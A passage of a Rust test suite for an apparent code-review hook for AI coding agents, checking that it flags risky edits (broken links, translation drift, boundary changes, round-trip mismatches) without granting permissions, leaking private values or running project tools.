    save(&p, "a.html", &old.replace("/old", "/new"));
    let e = saved(&p, "a.html", " href='/old'>", " href='/new'>");
    assert!(p.workflow(e).to_string().contains("hreflang=de"));
}

#[test]
fn workflow_diff_check_reviews_script_edits_without_wrapping_or_repeating() {
    let p = Project::new();
    let old = r#"{"card":"Hello {name}"}"#;
    let new = r#"{"card":"Hello {user}"}"#;
    let paths = [
        "messages/en/card.json",
        "messages/fr/card.json",
        "messages/es/card.json",
    ];
    for path in paths {
        save(&p, path, old);
    }
    baseline(&p);
    save(&p, paths[0], new);
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    save(&p, paths[1], new);
    for cmd in [
        "git status -sb",
        "git diff",
        "git diff --check -- src",
        "git diff --check --cached",
        "echo git diff --check",
        "git diff --check && git status",
    ] {
        assert_eq!(p.workflow(p.bash(cmd)), json!({}), "{cmd}");
    }
    let mut remote = p.bash("git diff --check");
    remote["tool_target_is_remote"] = json!(true);
    assert_eq!(p.workflow(remote), json!({}));
    let result = p.workflow(p.bash("git diff --check"));
    let h = &result["hookSpecificOutput"];
    assert_eq!(h["hookEventName"], "PreToolUse", "{result}");
    let hint = h["additionalContext"].as_str().unwrap();
    assert!(hint.contains(paths[2]) && hint.contains("/card") && !hint.contains("Hello"));
    assert!(h.get("permissionDecision").is_none() && h.get("updatedInput").is_none());
    let mut again = p.bash("git diff --check HEAD");
    again["tool_use_id"] = json!("different");
    assert_eq!(p.workflow(again), json!({}));
    assert_eq!(p.stop("first-turn"), json!({}));
}

#[test]
fn workflow_diff_check_respects_stage_and_declines_ties_or_conflicting_edits() {
    let p = Project::new();
    let old = r#"<html lang="en"><script src="/assets/site.js?v=one"></script></html>"#;
    let new = old.replace("one", "two");
    let paths = [
        "public/index.html",
        "public/ja/index.html",
        "public/es/index.html",
        "public/de/index.html",
    ];
    for path in paths {
        save(&p, path, old);
    }
    baseline(&p);
    let check = || p.workflow(p.bash("git diff --check HEAD"));
    save(&p, paths[0], &new);
    save(&p, paths[1], &new);
    assert_eq!(check(), json!({}));
    save(&p, paths[2], &old.replace("one", "three"));
    assert_eq!(check(), json!({}));
    save(&p, paths[2], &new);
    git(&p.root, &["add", "public"]);
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    let result = check();
    assert!(result["hookSpecificOutput"]["additionalContext"]
        .as_str()
        .unwrap()
        .contains(paths[3]));
    save(&p, paths[3], &new);
    let mut next = p.bash("git diff --check HEAD");
    next["turn_id"] = json!("later");
    assert_eq!(p.workflow(next), json!({}));
}

#[test]
fn workflow_diff_check_does_not_repeat_the_other_half_of_a_key_rename() {
    let p = Project::new();
    let old = r#"{"old":"Hello","title":"Title"}"#;
    let new = r#"{"new":"Hello","title":"Title"}"#;
    let paths = [
        "messages/en/note.json",
        "messages/ja/note.json",
        "messages/de/note.json",
    ];
    for rel in paths {
        save(&p, rel, old);
    }
    baseline(&p);
    for rel in &paths[..2] {
        save(&p, rel, new);
    }
    let mut event = saved(&p, paths[0], old, new);
    event["session_id"] = json!("private-session");
    event["turn_id"] = json!("first-turn");
    assert!(p.workflow(event)["hookSpecificOutput"]["additionalContext"].is_string());
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    let mut later = p.bash("git diff --check");
    later["turn_id"] = json!("later");
    assert!(p.workflow(later.clone())["hookSpecificOutput"]["additionalContext"].is_string());
    later["tool_use_id"] = json!("again");
    assert_eq!(p.workflow(later), json!({}));
}

#[test]
fn workflow_diff_check_does_not_pool_unrelated_dictionaries() {
    let p = Project::new();
    for (language, key) in [
        ("en", "title"),
        ("es", "title"),
        ("fr", "label"),
        ("de", "label"),
    ] {
        save(
            &p,
            &format!("messages/{language}/home.json"),
            &json!({(key): "Home"}).to_string(),
        );
    }
    baseline(&p);
    save(&p, "messages/en/home.json", r#"{"title":"Home","ok":"OK"}"#);
    save(&p, "messages/fr/home.json", r#"{"label":"Home","ok":"OK"}"#);
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

#[test]
fn workflow_new_patch_can_still_report_a_second_field() {
    let p = Project::new();
    let en = "messages/en/two.json";
    let initial = r#"{"a":"{first}","z":"{last}"}"#;
    let once = r#"{"a":"{firstName}","z":"{last}"}"#;
    let twice = r#"{"a":"{givenName}","z":"{familyName}"}"#;
    for path in [en, "messages/es/two.json"] {
        save(&p, path, initial);
    }
    baseline(&p);
    save(&p, en, once);
    assert!(
        p.workflow(saved(&p, en, initial, once))["hookSpecificOutput"]["additionalContext"]
            .as_str()
            .unwrap()
            .contains("/a ")
    );
    save(&p, en, twice);
    let mut next = saved(&p, en, once, twice);
    next["tool_use_id"] = json!("another");
    assert!(p.workflow(next)["hookSpecificOutput"]["additionalContext"]
        .as_str()
        .unwrap()
        .contains("/z "));
}

#[test]
fn workflow_diff_check_skips_external_content_filters() {
    let p = Project::new();
    let paths = [
        "messages/en/n.json",
        "messages/de/n.json",
        "messages/fr/n.json",
    ];
    for rel in paths {
        save(&p, rel, r#"{"note":"{old}"}"#);
    }
    baseline(&p);
    for rel in &paths[..2] {
        save(&p, rel, r#"{"note":"{new}"}"#);
    }
    git(
        &p.root,
        &["config", "filter.audit.clean", "cat > filter-invoked"],
    );
    save(&p, ".gitattributes", "*.json filter=audit\n");
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    assert!(!p.root.join("filter-invoked").exists());
}

#[test]
fn continuity_reports_disappearing_structure_and_deduplicates_across_events() {
    let p = Project::new();
    let sections = "<div id='a'></div><div id='b'></div><div id='c'></div>";
    let from =
        format!("<nav><a href='#a'>A</a><a href='#b'>B</a><a href='#c'>C</a></nav>{sections}");
    save(&p, "manual.html", &from);
    baseline(&p);
    save(&p, "manual.html", sections);
    let e = saved(&p, "manual.html", &from, sections);
    let result = p.workflow(e.clone());
    assert!(result.to_string().contains("3 local links"), "{result}");
    assert_eq!(p.workflow(e), json!({}));
    let mut check = p.bash("git diff --check");
    check["session_id"] = json!("local");
    check["turn_id"] = json!("turn");
    assert_eq!(p.workflow(check), json!({}));
    let check = p.workflow(p.bash("git diff --check"));
    assert!(check.to_string().contains("3 local links"), "{check}");
    assert!(check["hookSpecificOutput"].get("updatedInput").is_none());
    git(&p.root, &["add", "manual.html"]);
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    let mut staged = p.bash("git diff --check HEAD");
    staged["turn_id"] = json!("next");
    assert!(p.workflow(staged).to_string().contains("3 local links"));
}

#[test]
fn continuity_observes_project_requirements_without_echoing_values_or_running_checks() {
    let p = Project::new();
    let from = "export const caption = 'Reserved for reviewers';";
    let to = "export const caption = 'Temporary';";
    save(&p, "src/badge.ts", from);
    save(
        &p,
        "src/badge.test.ts",
        "assert.equal(caption, 'Reserved for reviewers');",
    );
    baseline(&p);
    save(&p, "src/badge.ts", to);
    let result = p.workflow(saved(&p, "src/badge.ts", from, to)).to_string();
    assert!(
        result.contains("src/badge.test.ts:1") && result.contains("expectation"),
        "{result}"
    );
    assert!(!result.contains("Reserved") && !result.contains("Temporary"));
    save(
        &p,
        "src/badge.test.ts",
        "assert.equal(caption, 'Temporary');",
    );
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    save(&p,".muninn/contracts.toml","[[invariants]]\nid='wording'\nanchor='src/*.ts'\nmust_contain=['Reserved for reviewers']\nreason='not for prompts'\n");
    let mut e = saved(&p, "src/badge.ts", from, to);
    e["turn_id"] = json!("second");
    let result = p.workflow(e).to_string();
    assert!(
        result.contains("wording")
            && !result.contains("Reserved")
            && !result.contains("not for prompts"),
        "{result}"
    );
}

#[test]
fn continuity_targets_boundary_cases_only_on_verified_local_changes() {
    let p = Project::new();
    let from = "def visible(size): return size >= 3";
    let to = "def visible(size): return size > 3";
    save(&p, "src/shelf.py", from);
    save(
        &p,
        "tests/test_shelf.py",
        "def test_visible(): assert visible(4)",
    );
    baseline(&p);
    save(&p, "src/shelf.py", to);
    let event = saved(&p, "src/shelf.py", from, to);
    let mut failed = event.clone();
    failed["tool_response"] = json!("Exit code: 1");
    assert_eq!(p.workflow(failed), json!({}));
    let mut remote = event.clone();
    remote["tool_target_is_remote"] = json!(true);
    assert_eq!(p.workflow(remote), json!({}));
    let result = p.workflow(event);
    let text = result.to_string();
    assert!(
        text.contains("equality") && text.contains("tests/test_shelf.py"),
        "{text}"
    );
    assert!(result["hookSpecificOutput"]
        .get("permissionDecision")
        .is_none());
    save(
        &p,
        "tests/test_shelf.py",
        "def test_visible(): assert not visible(3)",
    );
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

#[test]
fn continuity_skips_ignored_private_and_mismatched_content() {
    let p = Project::new();
    save(&p, ".gitignore", "build/\n");
    let from = r#"{"values":{"u":0,"v":0,"w":0},"other":1}"#;
    let to = r#"{"values":{},"other":1}"#;
    for rel in ["build/data.json", "credentials.json", "a.json"] {
        save(&p, rel, to);
        let e = saved(
            &p,
            rel,
            from,
            if rel == "a.json" { "unrelated" } else { to },
        );
        assert_eq!(p.workflow(e), json!({}), "{rel}");
    }
    let out = p.workflow(saved(&p, "a.json", from, to));
    assert!(out.to_string().contains("3 keys"), "{out}");
}

#[test]
fn continuity_handles_pure_insertions_and_keeps_one_invariant_diagnostic() {
    let p = Project::new();
    save(&p,".muninn/contracts.toml","[[invariants]]\nid='retired'\nanchor='src/*.ts'\nmust_not_contain=['oldName()']\nreason='Use current API'\n");
    save(&p, "src/entry.ts", "start();");
    baseline(&p);
    save(&p, "src/entry.ts", "start();\noldName();");
    let mut e = saved(&p, "src/entry.ts", "a", "b");
    e["tool_input"]["command"] = json!(
        "*** Begin Patch\n*** Update File: src/entry.ts\n@@\n start();\n+oldName();\n*** End Patch"
    );
    let hint = p.workflow(e.clone()).to_string();
    assert!(
        hint.contains("retired") && !hint.contains("oldName"),
        "{hint}"
    );
    let full = p.hook(e).to_string();
    assert!(
        full.contains("retired") && !full.contains("project invariant"),
        "{full}"
    );
}

#[test]
fn continuity_fallback_only_points_to_existing_project_tests() {
    let p = Project::new();
    let a = "const count = input ?? 5;";
    let b = "const count = input || 5;";
    save(&p, "src/count.js", a);
    save(&p, "src/count.spec.js", "assert.equal(count, 5);");
    baseline(&p);
    save(&p, "src/count.js", b);
    let r = p.workflow(saved(&p, "src/count.js", a, b)).to_string();
    assert!(r.contains("fallback") && r.contains("count.spec.js"), "{r}");
}

#[cfg(unix)]
#[test]
fn continuity_does_not_follow_a_linked_test_directory() {
    let p = Project::new();
    let outside = p.temp.path().join("outside");
    fs::create_dir(&outside).unwrap();
    fs::write(
        outside.join("test_shelf.py"),
        "assert name == 'Northern station'",
    )
    .unwrap();
    std::os::unix::fs::symlink(&outside, p.root.join("tests")).unwrap();
    let old = "name='Northern station'";
    let new = "name='Other'";
    save(&p, "src/shelf.py", old);
    baseline(&p);
    save(&p, "src/shelf.py", new);
    assert_eq!(p.workflow(saved(&p, "src/shelf.py", old, new)), json!({}));
}

#[test]
fn continuity_uses_cached_history_only_as_a_pointer_to_live_evidence() {
    let p = Project::new();
    let old = "const label = 'Personal settings';";
    let new = "const label = 'Preferences';";
    save(&p, "web/menu.ts", old);
    save(
        &p,
        "tests/sidebar.spec.ts",
        "expect(actual).toEqual('Personal settings');",
    );
    baseline(&p);
    let head = git(&p.root, &["rev-parse", "HEAD"]);
    let cache = |id: &str| {
        save(
            &p,
            ".git/muninn/cochange.bin",
            &json!({"head_oid":id,"partners":{"web/menu.ts":["tests/sidebar.spec.ts"]}})
                .to_string(),
        )
    };
    save(&p, "web/menu.ts", new);
    let e = saved(&p, "web/menu.ts", old, new);
    cache("stale");
    assert_eq!(p.workflow(e.clone()), json!({}));
    cache(head.trim());
    assert!(p
        .workflow(e)
        .to_string()
        .contains("tests/sidebar.spec.ts:1"));
}

const DECISION_OLD: &str =
    "export function route(x) {\n  if (!x.ready) return null;\n  return open(x);\n}\n";
const DECISION_NEW: &str = "export function route(x) {\n  if (x.closed) return null;\n  if (x.ready) return open(x);\n  return defer(x);\n}\n";

#[test]
fn branch_count_alone_never_delegates_or_changes_permissions() {
    let p = Project::new();
    let path = "src/router.ts";
    save(&p, path, DECISION_OLD);
    baseline(&p);
    save(&p, path, DECISION_NEW);
    assert_eq!(
        p.workflow(saved(&p, path, DECISION_OLD, DECISION_NEW)),
        json!({})
    );
    for cmd in [
        "git status",
        "git diff",
        "git diff --check -- src",
        "git diff --check && echo ok",
    ] {
        assert_eq!(p.workflow(p.bash(cmd)), json!({}));
    }
    let cmd = "git diff --check";
    for field in [
        "agent_id",
        "agent_type",
        "parent_thread_id",
        "tool_target_is_remote",
    ] {
        let mut event = p.bash(cmd);
        event[field] = json!(true);
        assert_eq!(p.workflow(event), json!({}), "{field}");
    }
    let reply = p.workflow(p.bash(cmd));
    assert_eq!(reply, json!({}));
    let mut again = p.bash("git diff --check HEAD");
    again["turn_id"] = json!("new-turn");
    again["tool_use_id"] = json!("different");
    assert_eq!(p.workflow(again), json!({}));
    assert_eq!(p.stop("first-turn"), json!({}));
}

#[test]
fn complexity_is_silent_with_or_without_companion_tests() {
    let p = Project::new();
    save(&p, "src/router.ts", DECISION_OLD);
    save(&p, "src/router.test.ts", "test('a', one);");
    baseline(&p);
    let check = || p.workflow(p.bash("git diff --check"));
    save(&p, "src/router.ts", &DECISION_OLD.replace("open", "start"));
    assert_eq!(check(), json!({}));
    save(&p, "src/router.ts", DECISION_NEW);
    save(&p, "src/router.test.ts", "test('b', two);");
    assert_eq!(check(), json!({}));
    save(&p, "src/router.test.ts", "test('a', one);");
    git(&p.root, &["add", "src/router.ts"]);
    assert_eq!(check(), json!({}));
    save(&p, "src/router.ts", &DECISION_NEW.replace("open", "start"));
    assert_eq!(check(), json!({}));
    assert_eq!(p.workflow(p.bash("git diff --check HEAD")), json!({}));
}

#[test]
fn full_hook_never_grants_permission_or_calls_a_reviewer() {
    let p = Project::new();
    save(&p, "src/router.ts", DECISION_OLD);
    baseline(&p);
    save(&p, "src/router.ts", DECISION_NEW);
    let mut b = p.bash("git diff --check");
    b["harness"] = json!("claude");
    let call = |e| p.send(p.cli().args(["hook", "claude", "--event", "PreToolUse"]), e);
    let mut child = b.clone();
    child["agent_id"] = json!("subagent");
    assert!(!call(child).to_string().contains("HM-REVIEW/1"));
    let reply = call(b);
    assert!(!reply.to_string().contains("HM-REVIEW/1"), "{reply}");
    assert!(reply["hookSpecificOutput"]
        .get("permissionDecision")
        .is_none());
}

#[test]
fn complexity_and_comments_stay_quiet_across_multiple_files() {
    let p = Project::new();
    for f in ["src/a.ts", "src/b.ts"] {
        save(&p, f, DECISION_OLD);
    }
    baseline(&p);
    let check = || p.workflow(p.bash("git diff --check HEAD"));
    save(&p, "src/a.ts", DECISION_NEW);
    assert_eq!(check(), json!({}));
    save(&p, "src/a.ts", &format!("// note\n{DECISION_NEW}"));
    assert_eq!(check(), json!({}));
    save(&p, "src/b.ts", DECISION_NEW);
    assert_eq!(check(), json!({}));
    assert_eq!(check(), json!({}));
}

#[test]
fn unrelated_staged_tests_never_trigger_speculative_reviews() {
    let p = Project::new();
    for f in ["src/a.ts", "src/b.ts"] {
        save(&p, f, DECISION_OLD);
    }
    baseline(&p);
    save(&p, "src/a.ts", DECISION_NEW);
    save(&p, "src/a.test.ts", "test('new branch', check);");
    git(&p.root, &["add", "src"]);
    let check = || p.workflow(p.bash("git diff --check HEAD"));
    assert_eq!(check(), json!({}));
    save(&p, "src/b.ts", DECISION_NEW);
    assert_eq!(check(), json!({}));
}

#[test]
fn local_delivery_requires_a_concrete_regression_without_delegating() {
    let p = Project::new();
    save(&p, "src/router.ts", DECISION_OLD);
    let old = "<p><a href='/docs/terms'>Service conditions</a></p>";
    let new = "<p>Service conditions</p>";
    save(&p, "help.html", old);
    baseline(&p);
    save(&p, "src/router.ts", DECISION_NEW);
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    save(&p, "help.html", new);
    let note = p.workflow(saved(&p, "help.html", old, new));
    assert!(note.to_string().contains("link label"), "{note}");
    git(&p.root, &["add", "help.html"]);
    let check = || p.workflow(p.bash("git commit -m 'update guide'"));
    let reply = check();
    assert!(reply.to_string().contains("link label"), "{reply}");
    assert!(reply["hookSpecificOutput"]
        .get("permissionDecision")
        .is_none());
    assert_eq!(check(), json!({}));
    assert_eq!(
        p.workflow(p.bash("git commit -m done && echo ok")),
        json!({})
    );
}

#[test]
fn local_delivery_compares_item_identity_and_ignores_synchronized_changes() {
    let p = Project::new();
    let old = "<div data-sku='other' data-price='39'></div><b data-sku='private-name' data-price='19'></b><aside data-sku='private-name' data-price='19'></aside>";
    let new = old.replacen("'19'", "'29'", 1);
    save(&p, "shop.html", old);
    baseline(&p);
    save(&p, "shop.html", &new);
    let reply = p.workflow(saved(&p, "shop.html", old, &new)).to_string();
    assert!(
        reply.contains("disagree") && !reply.contains("private-name"),
        "{reply}"
    );
    save(&p, "shop.html", &old.replace("'19'", "'29'"));
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

fn learned_edit(
    p: &Project,
    path: &str,
    before: &str,
    after: &str,
    id: &str,
    home: &Path,
    mode: &str,
) -> Value {
    save(p, path, after);
    let mut ev = saved(p, path, before, after);
    ev["turn_id"] = json!(id);
    ev["tool_use_id"] = json!(id);
    p.send(
        p.cli()
            .env("MUNINN_LEARN", mode)
            .env("MUNINN_HOME", home)
            .arg("codex-hook"),
        ev,
    )
}

#[test]
fn relationships_revalidate_peers_and_respect_privacy_and_learning_scope() {
    let p = Project::new();
    let home = p.temp.path().join("learn");
    let a = r#"{"sku":"private-sku","price":20,"currency":"USD"}"#;
    let b = r#"{"sku":"private-sku","price":25,"currency":"USD"}"#;
    let peer = "<b data-currency='USD' data-price='20' data-sku='private-sku'></b>";
    assert_eq!(
        learned_edit(&p, "cart.html", "<b>Old</b>", peer, "a", &home, "project"),
        json!({})
    );
    let hint = learned_edit(&p, "plans.json", a, b, "b", &home, "project").to_string();
    assert!(
        hint.contains("cart.html")
            && hint.contains("previous value")
            && !hint.contains("private-sku"),
        "{hint}"
    );
    assert_eq!(
        learned_edit(&p, "plans.json", a, b, "c", &home, "off"),
        json!({})
    );
    save(&p, "cart.html", &peer.replace("20", "25"));
    assert_eq!(
        learned_edit(&p, "plans.json", a, b, "d", &home, "project"),
        json!({})
    );
    save(&p, "cart.html", peer);
    save(&p, ".gitignore", "cart.html\n");
    assert_eq!(
        learned_edit(&p, "plans.json", a, b, "e", &home, "project"),
        json!({})
    );
    assert!(!home.join("auto-v2/repairs-v1.json").exists());
    assert!(!p.root.join(".git/muninn").exists());
}

#[test]
fn repair_priority_needs_two_distinct_recoveries_and_never_creates_a_rule() {
    let p = Project::new();
    let q = Project::new();
    let home = p.temp.path().join("learn");
    let old = "<p><a href='/catalog/inventory'>Private Label</a></p>";
    let new = "<p>Private Label</p>";
    let sample = |id: &str, mode: &str| {
        learned_edit(&q, "other.html", old, new, id, &home, mode).to_string()
    };
    for (i, name) in ["a.html", "a.html", "b.html"].into_iter().enumerate() {
        assert!(!sample(&format!("probe{i}"), "shared").contains("recurring"));
        let answer = learned_edit(&p, name, old, new, &format!("break{i}"), &home, "shared");
        assert!(answer.to_string().contains("link label"));
        assert_eq!(
            learned_edit(&p, name, new, old, &format!("fix{i}"), &home, "shared"),
            json!({})
        );
    }
    assert!(sample("last", "shared").contains("recurring repair"));
    assert!(!sample("private", "project").contains("recurring"));
    assert!(!sample("off", "off").contains("recurring"));
    assert_eq!(
        learned_edit(
            &q,
            "other.html",
            old,
            &old.replace("inventory", "updated"),
            "ok",
            &home,
            "shared"
        ),
        json!({})
    );
    let counts = fs::read_to_string(home.join("auto-v2/repairs-v1.json")).unwrap();
    assert_eq!(
        serde_json::from_str::<Value>(&counts)
            .unwrap()
            .as_object()
            .unwrap()
            .len(),
        1
    );
    assert!(!counts.contains("html") && !counts.contains("catalog") && !counts.contains("Private"));
    assert!(!q.root.join(".muninn/contracts.toml").exists());
}

#[test]
fn verification_maps_an_unconventional_test_and_never_treats_a_preview_as_proof() {
    if !Command::new("node")
        .arg("-v")
        .output()
        .is_ok_and(|o| o.status.success())
    {
        return;
    }
    let p = Project::new();
    let home = p.temp.path().join("learn");
    let old = "export const caption = 'Stored label';";
    let new = "export const caption = 'Revised label';";
    save(&p, "lib/title.mjs", old);
    save(&p,"tests/composition.test.mjs","import { caption } from '../lib/title.mjs';\nimport assert from 'node:assert';\nassert.equal(caption, 'Stored label');");
    baseline(&p);
    let verify = |fast: bool| {
        let mut cmd = p.cli();
        cmd.env("MUNINN_HOME", &home)
            .env("MUNINN_LEARN", "project")
            .args(["verify", "--json", "lib/title.mjs"]);
        if fast {
            cmd.arg("--fast");
        }
        let out = cmd.output().unwrap();
        assert!(out.status.success(), "{out:?}");
        serde_json::from_slice::<Value>(&out.stdout).unwrap()
    };
    let fast = verify(true);
    assert_eq!(fast["executed_runs"], 0);
    assert!(!home.join("auto-v2").exists());
    let result = verify(false);
    assert_eq!(
        result["test_evidence"]["tests/composition.test.mjs"], "passed",
        "{result}"
    );
    let msg = learned_edit(&p, "lib/title.mjs", old, new, "use", &home, "project").to_string();
    assert!(
        msg.contains("composition.test.mjs:3") && !msg.contains("Stored label"),
        "{msg}"
    );
    save(&p, "lib/title.mjs", old);
    verify(false);
    save(
        &p,
        "tests/composition.test.mjs",
        "// moved\nassert.equal(caption, 'Stored label');",
    );
    assert_eq!(
        learned_edit(&p, "lib/title.mjs", old, new, "skip", &home, "project"),
        json!({})
    );
}

#[test]
fn commit_scope_excludes_unstaged_mixed_and_shell_commands_and_preserves_git_state() {
    let p = Project::new();
    let old = "<p><a href='/plans'>Discover options</a></p>";
    let new = "<p>Discover options</p>";
    save(&p, "page.html", old);
    baseline(&p);
    save(&p, "page.html", new);
    let commit = || p.workflow(p.bash("git commit -m update"));
    assert_eq!(commit(), json!({}));
    git(&p.root, &["add", "page.html"]);
    save(&p, "page.html", &format!("{new}\n<p>Additional note</p>"));
    assert_eq!(commit(), json!({}));
    git(&p.root, &["add", "page.html"]);
    for cmd in [
        "git commit -m x && echo ok",
        "git commit -m update -- page.html",
        "git commit -am update",
        "git commit -m \"$(echo update)\"",
    ] {
        assert_eq!(p.workflow(p.bash(cmd)), json!({}));
    }
    let head = git(&p.root, &["rev-parse", "HEAD"]);
    let diff = git(&p.root, &["diff", "--cached"]);
    let note = commit();
    assert!(note.to_string().contains("link label"), "{note}");
    assert_eq!(git(&p.root, &["rev-parse", "HEAD"]), head);
    assert_eq!(git(&p.root, &["diff", "--cached"]), diff);
}

#[test]
fn verify_previews_and_hooks_agree_even_when_git_packed_the_baseline() {
    let p = Project::new();
    let a = "<h2 id='intro'>Guide</h2><p>Welcome</p>";
    let b = a.replace("><p>", r">\n<p>");
    save(&p, "index.html", a);
    baseline(&p);
    git(&p.root, &["repack", "-ad"]);
    save(&p, "index.html", &b);
    let hinted = p.workflow(p.bash("git diff --check"));
    assert!(
        hinted.to_string().contains("literal whitespace"),
        "{hinted}"
    );
    let response = p
        .cli()
        .args(["verify", "--fast", "--json", "index.html"])
        .output()
        .unwrap();
    let value: Value = serde_json::from_slice(&response.stdout).unwrap();
    assert_eq!(value["executed_runs"], 0);
    assert_eq!(
        value["transition_reviews"][0],
        hinted["hookSpecificOutput"]["additionalContext"]
    );
}

#[test]
fn local_references_detect_removed_bindings_without_running_project_tools() {
    let p = Project::new();
    let f = "scripts/export.mjs";
    let old = "const confidentialLabel = 19;";
    let new = "const changedLabel = 28;";
    let use_site = "\nconst report = { value: confidentialLabel };\n";
    save(&p, f, &format!("{old}{use_site}"));
    baseline(&p);
    save(&p, f, &format!("{new}{use_site}"));
    let s = p.workflow(saved(&p, f, old, new)).to_string();
    assert!(
        s.contains("removed binding") && s.contains("export.mjs:2"),
        "{s}"
    );
    assert!(!s.contains("confidentialLabel") && !s.contains("permissionDecision"));
    save(
        &p,
        f,
        "const changedLabel = 28;\nconst report = { value: changedLabel };\n",
    );
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

#[test]
fn local_references_validate_a_registry_only_against_an_established_relation() {
    let p = Project::new();
    let f = "src/catalog.ts";
    let old = "const items = [{categoryId: 'a'}, {categoryId: 'b'}];";
    let new = "const items = [{categoryId: 'a'}, {categoryId: 'b'}, {categoryId: 'hidden-value'}];";
    let header = "const categories = [{id: 'a'}, {id: 'b'}];\n";
    save(&p, f, &format!("{header}{old}"));
    baseline(&p);
    save(&p, f, &format!("{header}{new}"));
    let s = p.workflow(p.bash("git diff --check")).to_string();
    assert!(s.contains("registry") && !s.contains("hidden-value"), "{s}");
    save(
        &p,
        f,
        &format!("{}{new}", header.replace("];", ", {id: 'hidden-value'}];")),
    );
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

#[test]
fn local_references_bundle_removed_links_to_unchanged_pages() {
    let p = Project::new();
    for name in ["raven", "finch"] {
        save(
            &p,
            &format!("www/guides/{name}.html"),
            &format!("<a href='/catalog/{name}?lang=en#intro'><strong>Visit</strong></a>"),
        );
        save(&p, &format!("www/catalog/{name}.html"), "<h1>Item</h1>");
    }
    baseline(&p);
    for name in ["raven", "finch"] {
        save(
            &p,
            &format!("www/guides/{name}.html"),
            "<p>Revised article</p>",
        );
    }
    let v = p.workflow(p.bash("git diff --check"));
    let s = v.to_string();
    assert!(
        s.contains("2 cross-page links") && s.contains("www/catalog/finch.html"),
        "{s}"
    );
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

#[test]
fn local_references_avoid_stale_missing_private_redirected_and_rewritten_routes() {
    let p = Project::new();
    save(&p, ".gitignore", "www/items/ignored.html\n");
    for name in [
        "removed",
        "moved",
        "untracked",
        "redirect",
        "ignored",
        "rewrite",
        "modified",
        "example",
    ] {
        let body = format!("<a href='/items/{name}'><i>Open</i></a>");
        save(
            &p,
            &format!("www/pages/{name}.html"),
            &if name == "example" {
                format!("<pre>{body}</pre>")
            } else {
                body
            },
        );
        if name != "untracked" {
            save(
                &p,
                &format!("www/items/{name}.html"),
                if name == "redirect" {
                    "<meta http-equiv='refresh' content='0;url=/next'>"
                } else {
                    "<p>Active</p>"
                },
            );
        }
    }
    baseline(&p);
    fs::remove_file(p.root.join("www/items/removed.html")).unwrap();
    fs::rename(
        p.root.join("www/items/moved.html"),
        p.root.join("www/items/new.html"),
    )
    .unwrap();
    save(&p, "www/items/untracked.html", "<p>New</p>");
    save(&p, "www/items/modified.html", "<p>Changed</p>");
    for name in [
        "removed",
        "moved",
        "untracked",
        "redirect",
        "ignored",
        "modified",
        "example",
    ] {
        save(&p, &format!("www/pages/{name}.html"), "<p>Revised</p>");
    }
    save(
        &p,
        "www/pages/rewrite.html",
        "<a href='../items/rewrite.html#top'>Revised</a>",
    );
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
}

#[test]
fn behavior_witness_distinguishes_relevant_assertions_from_other_test_edits() {
    let p = Project::new();
    let path = "src/range.ts";
    let before = "export function fits(x: number) { return x >= 1 && x <= 8; }";
    let after = "export function fits(x: number) { return x >= 1 && x < 8; }";
    save(&p, path, before);
    save(&p, "src/range.test.ts", "assert.equal(fits(2), true);");
    baseline(&p);
    save(&p, path, after);
    save(&p, "src/range.test.ts", "assert.equal(fits(3), true);");
    let text = p.workflow(saved(&p, path, before, after)).to_string();
    assert!(
        text.contains("input 8") && text.contains("true → false"),
        "{text}"
    );
    assert!(!text.contains("permissionDecision"));
    save(&p, "src/range.test.ts", "assert.equal(fits(8), false);");
    let mut ev = p.bash("git diff --check");
    ev["turn_id"] = json!("after");
    assert_eq!(p.workflow(ev), json!({}));
}

#[test]
fn behavior_witness_traces_a_new_state_write_before_an_existing_rejection() {
    let p = Project::new();
    let start="function Form() { const [selection, change] = useState(''); function submit() { const value=clean(selection); ";
    let end = " const result=send(value); if (!result.ok) { warn(); return; } done(result); }}";
    let before = format!("{start}{end}");
    let after = format!("{start}if (value !== selection) change(value);{end}");
    save(&p, "editor.tsx", &before);
    baseline(&p);
    save(&p, "editor.tsx", &after);
    let text = p.workflow(p.bash("git diff --check")).to_string();
    assert!(
        text.contains("state write") && text.contains("early return"),
        "{text}"
    );
    assert!(!text.contains("selection") && !text.contains("permissionDecision"));
}

#[test]
fn round_trip_compares_both_ends_without_printing_the_payload() {
    let p = Project::new();
    let file = "src/journal.ts";
    let old = "export const pack = (p: Row) => JSON.stringify({a:p.title,b:p.details});";
    let new = "export const pack = (p: Row) => JSON.stringify({a:p.details,b:p.title});";
    let reader =
        "function unpack(s: string){const r=JSON.parse(s);return {title:r.a,details:r.b};}";
    save(&p, file, &format!("{old}\n{reader}"));
    baseline(&p);
    save(&p, file, &format!("{new}\n{reader}"));
    let s = p.workflow(saved(&p, file, old, new)).to_string();
    assert!(
        s.contains("round trip") && s.contains("journal.ts:1") && s.contains("line 2"),
        "{s}"
    );
    assert!(!s.contains("details") && !s.contains("permissionDecision"));
    save(
        &p,
        file,
        &format!(
            "{new}\n{}",
            reader.replace("title:r.a,details:r.b", "title:r.b,details:r.a")
        ),
    );
    let mut event = p.bash("git diff --check");
    event["turn_id"] = json!("repair");
    assert_eq!(p.workflow(event), json!({}));
}

#[test]
fn round_trip_finds_mismatched_tables_in_staged_json() {
    let p = Project::new();
    let file = "src/units.json";
    let old = r#"{"short":{"hour":"h","day":"d"},"long":{"h":"hour","d":"day"}}"#;
    save(&p, file, old);
    baseline(&p);
    save(&p, file, &old.replace("\"hour\":\"h\"", "\"hour\":\"hr\""));
    git(&p.root, &["add", file]);
    assert_eq!(p.workflow(p.bash("git diff --check")), json!({}));
    let text = p.workflow(p.bash("git commit -m update")).to_string();
    assert!(
        text.contains("round trip") && !text.contains("hour"),
        "{text}"
    );
}

#[test]
fn round_trip_detects_a_text_format_change_without_loading_the_module() {
    let p = Project::new();
